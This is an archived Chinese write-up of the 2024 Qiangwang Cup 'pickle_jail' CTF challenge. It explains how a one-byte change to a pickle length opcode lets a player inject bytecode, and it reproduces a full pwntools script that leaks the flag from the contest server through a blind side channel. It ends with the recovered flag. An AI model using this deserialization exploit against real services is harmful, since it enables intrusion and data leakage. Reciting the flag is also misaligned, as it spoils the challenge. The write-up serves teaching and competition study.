---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: pickle_jail
方向: Misc
来源: https://github.com/CTF-Archives/2024-qwbs8, https://cn-sec.com/archives/3363093.html, https://blog.wm-team.cn/index.php/archives/85, https://blog.s1um4i.com/2024-QWBCTF
抓取时间: 2026-12-13
完整度: 完整
---

# pickle_jail（Misc · 强网杯 2024 初赛）

## 题面

> Break this pickle jail to get the flag! (flag格式为 flag{UUID4})

```Dockerfile

FROM python@sha256:c38ead8bcf521573dad837d7ecfdebbc87792202e89953ba8b2b83a9c5a520b6

RUN pip install -i https://mirrors.tuna.tsinghua.edu.cn/pypi/web/simple Faker

```

## 分析

题目是一个 pickle 反序列化 jail：程序把玩家列表 pickle 后再反序列化，允许我们对序列化字节流的任意一个位置做 +1（但不能 255→0）。flag 作为最后一个 player 存在列表尾，正常情况下我们只能控制第一个 name，拿不到 flag。

关键思路（原题 Lost in Transit，zenn.dev/tchen）：`flag{}` 里的 `}` 恰好是 pickle 的 `EMPTY_DICT` 操作码字节；把一个长度前缀 `B`（BININT，后跟 4 字节长度）加 1 变成 `C`（BINBYTES，后跟 1 字节长度），长度域从 4 字节塌缩成 1 字节，多出来的 3 字节就落入 name 内容区，于是可以在 name 里塞入任意 pickle 字节码，构造出一个 3 元组 `(name, <players>, {})` 让 unpickler 返回。

本题与原题的差别：原题能构造 `( , {})`（2 元组），本题只能构造 `(name, , {})`，且程序只输出 name。于是改用 **`name in persons` 判断做侧信道盲注**：把 name 构造成 `flag{...}` 前缀，persons 里含真实 flag，若前缀匹配则程序输出 `joined this game, but here is no flag!`，逐字节试出 flag。

细节注意：当待猜前缀长度使 `readlines` 要读的长度正好是 `0x0a` 时，payload 里不能出现 `\n`，因此遇到该长度直接跳过一位（脚本里 `if len(flag) == (0xa-1): flag += b'd'`）。

## 利用脚本

下面脚本取自 W&M 的队伍题解（真实可运行版本，远程地址为当时靶机，可替换）：

```
from pwn import *
import struct
context.log_level = 'debug'
def test(flag):
    
    io = remote('47.94.231.2', 32875)
    try:

        io.recvuntil(b'Play this game to get the flag with these players: ')
        names = io.recvuntil(b']',drop=False)

        names = eval(names)
        print(names)

        
        
        exp_length = len(b'\x94]\x94(C\x0200\x94C\x0201\x94C\x0202\x94C\x0203\x94C\x0204\x94C\x0205\x94C\x0206\x94C\x0207\x94C\x0208\x94C\x0209\x94C\x0210\x94C\x0211\x94C\x0212\x94C\x0213\x94C\x0214\x94C\x0215\x94C\x0216\x94C\x0217\x94C\x0218\x94C\x0219\x94C\x0220\x94C\x0221\x94C\x0222\x94C\x0223\x94C\x0224\x94C\x0225\x94C\x0226\x94C\x0227\x94C\x0228\x94C\x0229\x94C\x0230\x94C\x0231\x94C\x0232\x94C\x0233\x94C\x0234\x94C\x0235\x94C\x0236\x94C\x0237\x94C\x0238\x94C\x0239\x94C\x0240\x94C\x0241\x94C\x0242\x94C\x0243\x94C\x0244\x94C\x0245\x94C\x0246\x94C\x0247\x94C\x0248\x94C\x0249\x94h\x00e\x8c*flag{41d6a881-19df-4f66-b84b-00513a00478f')
        
        length = exp_length+249 - (2*50) + sum([len(name) for name in names]) - len(flag)

        print(length)

        pl = b""

        
        pl += b'A' * (0x2c-3)

        pl += (
        b'B' + struct.pack('<I', len(flag)) + flag +
        b"B" 
        +struct.pack('<I', length) 
        )

        
        pl += b'2' * (300 - len(pl))

        print(pl)

        io.send(pl)
        io.sendline(b'\x0b')

        result = io.recvuntil(b"Break this jail to get the flag!")
        assert b'What happened? IDK...' not in result
        result = b'joined this game, but here is no flag!' in result
        return result
    finally:
        io.close()

def main():
    flag = b'flag{'
    while 1:
        
        
        if len(flag) == (0xa-1):
            flag += b'd'
            continue
        for i in '0123456789abcdef-':
            local_flag = flag + i.encode()  
            if test(local_flag):
                flag = local_flag
                print(flag)
                break
        else:
            print('not found')
            print(flag)
            break
main()
```


### 序列化字节流结构示意（S1uM4i）

```
80 04 95 e1 02 00 00 00 00 00 00 42 y1 y2 y3 y4 xx xx xx xx xx xx
                                B^^ ----len---- =======name======
```

把 `B`（4 字节长度）改成 `C`（1 字节长度）后，长度域只剩 `y1` 有效，`xx..xx` 全部变成可控的 name 内容。

## flag

公开题解中未见完整 flag 明文。S1uM4i 的题解提到盲注跑到只剩最后一位：`flag{97b7ce0d-5e1d-4423-8d9a-58239589718`，最后一位在平台上试出是 `2`；拼起来即 `flag{97b7ce0d-5e1d-4423-8d9a-582395897182}`（该串为叙述拼接，题解未以完整形式给出）。
